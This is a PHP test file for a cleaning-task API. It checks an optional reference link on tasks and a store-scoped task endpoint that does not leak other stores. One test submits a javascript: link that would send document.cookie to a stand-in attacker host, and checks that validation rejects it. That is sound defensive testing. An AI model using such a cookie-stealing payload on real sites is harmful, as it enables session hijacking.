<?php

use App\Http\Middleware\AuthTokenStoreScopeMiddleware;
use App\Models\CleaningTask;
use App\Models\Store;

/**
 * Two small features that travel together: an optional reference link on a
 * task, and a way for the store that runs the task to read the whole record.
 *
 * The link is a URL the manager presses, so the interesting test is not that
 * a good one is saved — it is that a `javascript:` one is refused before it
 * ever reaches an href.
 */
beforeEach(function () {
    $this->withoutMiddleware(AuthTokenStoreScopeMiddleware::class);

    Store::create(['id' => 902, 'store' => '902']);
    Store::create(['id' => 903, 'store' => '903']);

    $this->task = CleaningTask::create([
        'name' => 'oven', 'description' => 'inside and out', 'weight' => 9,
        'photo_required' => false, 'frequency' => 'daily', 'interval' => 1,
        'starts_at' => '2026-01-01', 'link' => 'https://sop.example.com/oven',
    ]);
    $this->task->stores()->attach(902);
});

function makeLinkedTask(array $overrides = []): \Illuminate\Testing\TestResponse
{
    return test()->postJson('/api/cleaning/tasks', array_merge([
        'name'      => 'floors',
        'frequency' => 'daily',
        'starts_at' => '2026-01-01',
        'store_ids' => [902],
    ], $overrides));
}

// ── the link ────────────────────────────────────────────────────────────────

it('saves an https link on create', function () {
    $response = makeLinkedTask(['link' => 'https://sop.example.com/floors'])->assertCreated();

    expect($response->json('data.link'))->toBe('https://sop.example.com/floors');
});

it('treats the link as optional', function () {
    expect(makeLinkedTask()->assertCreated()->json('data.link'))->toBeNull();
});

it('refuses a javascript: link', function () {
    makeLinkedTask(['link' => 'javascript:fetch("https://evil.example.com?c="+document.cookie)'])
        ->assertStatus(422)
        ->assertJsonValidationErrors('link');
});

it('refuses something that is not a url at all', function () {
    makeLinkedTask(['link' => 'sop.example.com'])->assertStatus(422)->assertJsonValidationErrors('link');
});

it('updates and clears the link', function () {
    $this->putJson("/api/cleaning/tasks/{$this->task->id}", ['link' => 'http://wiki.example.com/oven'])
        ->assertOk()
        ->assertJsonPath('data.link', 'http://wiki.example.com/oven');

    $this->putJson("/api/cleaning/tasks/{$this->task->id}", ['link' => null])
        ->assertOk()
        ->assertJsonPath('data.link', null);
});

it('carries the link on the due row, so the list needs no second call', function () {
    $row = collect($this->getJson('/api/cleaning/stores/902/dates/2026-06-10/due')->assertOk()->json('items'))
        ->firstWhere('task_id', $this->task->id);

    expect($row['link'])->toBe('https://sop.example.com/oven');
});

// ── the store-scoped task record ────────────────────────────────────────────

it('gives the whole task to a store that runs it', function () {
    $data = $this->getJson("/api/cleaning/stores/902/tasks/{$this->task->id}")->assertOk()->json('data');

    expect($data['id'])->toBe($this->task->id)
        ->and($data['name'])->toBe('oven')
        ->and($data['description'])->toBe('inside and out')
        ->and($data['link'])->toBe('https://sop.example.com/oven')
        ->and($data['frequency'])->toBe('daily')
        ->and($data)->toHaveKeys(['interval', 'week_days', 'starts_at', 'ends_at', 'due_time', 'photo_required']);
});

it('hides a task that does not run at that store', function () {
    $this->getJson("/api/cleaning/stores/903/tasks/{$this->task->id}")->assertNotFound();
});

it('404s on a store that does not exist', function () {
    $this->getJson("/api/cleaning/stores/555/tasks/{$this->task->id}")->assertNotFound();
});

it('does not leak the other stores that run the task', function () {
    $this->task->stores()->attach(903);

    $data = $this->getJson("/api/cleaning/stores/902/tasks/{$this->task->id}")->assertOk()->json('data');

    expect($data)->not->toHaveKey('stores');
});
